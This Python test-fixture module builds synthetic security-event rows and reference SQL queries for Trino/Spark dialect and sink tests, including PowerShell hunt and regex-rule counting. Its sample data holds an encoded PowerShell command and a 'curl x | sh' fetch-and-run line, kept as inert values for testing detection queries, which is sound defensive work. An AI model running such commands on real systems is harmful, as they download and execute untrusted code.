"""Small synthetic fixtures for Trino dialect/sink tests, without private artifacts."""
import json
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
COLUMNS = [('eventid','string'),('eventtime','timestamp'),('cid','string'),('sid','string'),
           ('eventtype','string'),('activity_id','long'),('severity_id','long'),
           ('process__file__name','string'),('process__pid','long'),('actor__process__pid','long'),
           ('dst_endpoint__ip','string'),('dst_endpoint__port','long'),('query__hostname','string'),
           ('process__cmd_line','string'),('actor__process__cmd_line','string'),('is_alert','boolean')]
ATTRIBUTES = {'a.dot': 'a"b\\c\né', 'another.key': 'value', 'null.value': None}
ROWS = [
    ['p1','2026-01-01 12:00:00.001200','tenant','machine','process_activity',1,6,'powershell.exe',1,None,None,None,None,'powershell.exe -enc '+'A'*128,None,True],
    ['n1','2026-01-01 12:01:00','tenant','machine','network_activity',4,6,None,None,1,'10.0.0.1',443,None,None,None,False],
    ['d1','2026-01-01 12:02:00','tenant','machine','dns_activity',4,6,None,None,1,None,None,'example.org',None,None,None],
    ['f1','2026-01-01 12:03:00','tenant','machine','file_activity',4,6,None,None,None,None,None,None,None,'bash -c curl x | sh',None],
    ['p2','2026-01-01 12:00:00','tenant','other','process_activity',1,6,None,None,None,None,None,None,None,None,False],
    ['p3','2026-01-01 12:00:00.010000','tenant','other','process_activity',1,1,'bash',2,None,None,None,None,'bash -c true',None,False],
]
ROWS[0][0] = '10000000-0000-4000-8000-000000000000'
ROWS[-1][0] = 'f0000000-0000-4000-8000-000000000000'
# Exercise the full 206-column wide projection / sink expression as well as the
# smaller query shapes. The extra columns are intentionally sparse, as in OCSF.
EXTRA_FIELDS = 205-len(COLUMNS)
COLUMNS += [('extra_'+str(i),'string') for i in range(EXTRA_FIELDS)]
ROWS = [row+[None]*EXTRA_FIELDS for row in ROWS]


def spark_literal(value):
    return "'"+value.replace('\\','\\\\').replace("'","\\'")+"'"


def reference(path):
    path.mkdir(parents=True, exist_ok=True)
    suite = json.loads((ROOT/'sql/select/queries.json').read_text())
    table = 'bench.events.fixture VERSION AS OF 123'
    params = dict(table=table, process_name='`process__file__name`',process_pid='`process__pid`',
                  actor_pid='`actor__process__pid`', dst_ip='`dst_endpoint__ip`',dst_port='`dst_endpoint__port`',
                  dns_hostname='`query__hostname`',
                  shredded_scope="eventtype='file_activity'",residual_scope="eventtype='file_activity'",
                  shredded_expr="element_at(attributes,'a.dot')",residual_expr="element_at(attributes,'another.key')",
                  shredded_value=spark_literal(ATTRIBUTES['a.dot']),residual_value="'value'",
                  customer="'tenant'",start="'2026-01-01 12:00:00'",end="'2026-01-01 12:10:00'",
                  late_predicate='activity_id=4 AND severity_id=6',
                  zero_match_predicate="eventid='80000000-0000-4000-8000-000000000000'",
                  powershell_scope="eventtype='process_activity' AND activity_id=1 AND `process__file__name` IN ('powershell.exe','powershell','pwsh.exe','pwsh')",
                  powershell_command='`process__cmd_line`',
                  powershell_hunt_regex=spark_literal(json.loads((ROOT/'sql/select/powershell-hunt.json').read_text())['pattern']),
                  expanded_scope="eventtype='file_activity'",expanded_keys="'a.dot','another.key'",
                  attribute_generator='explode(e.attributes)',
                  attribute_payload='to_json(map_from_entries(array_sort(map_entries(attributes))))')
    params['wide_fields'] = ','.join('`'+name+'`' for name,_ in COLUMNS)+','+params['attribute_payload']+' AS attributes'
    rules = json.loads((ROOT/'sql/select/regex-rules.json').read_text())
    command = 'coalesce(`process__cmd_line`,`actor__process__cmd_line`)'
    params['regex_counts'] = ','.join(f'sum(CASE WHEN {command} RLIKE {spark_literal(r["pattern"])} THEN 1 ELSE 0 END) AS rule_{i}' for i,r in enumerate(rules))
    for query in suite:
        (path/(query['id']+'-map.sql')).write_text(query['sql'].format(**params)+';\n')
    values = {'query-suite.json':suite,'status.json':{'status':'success'},
              'zero-match-selection.json':{'expectedMatches':0,'candidateDataFiles':1},
              'manifest.json':{'engine':'oss','sparkVersion':'4.1.4','icebergVersion':'1.12.0'},
              'table-state.json':{'table':'bench.events.fixture','snapshot':123,'schema':{'fields':[]},'stats':{'rows':len(ROWS)}},
              'query-validation.json':[{'query':q['id'],'table':'map','fingerprint':['0','0','0']} for q in suite]}
    for name,value in values.items():
        (path/name).write_text(json.dumps(value))
    return suite
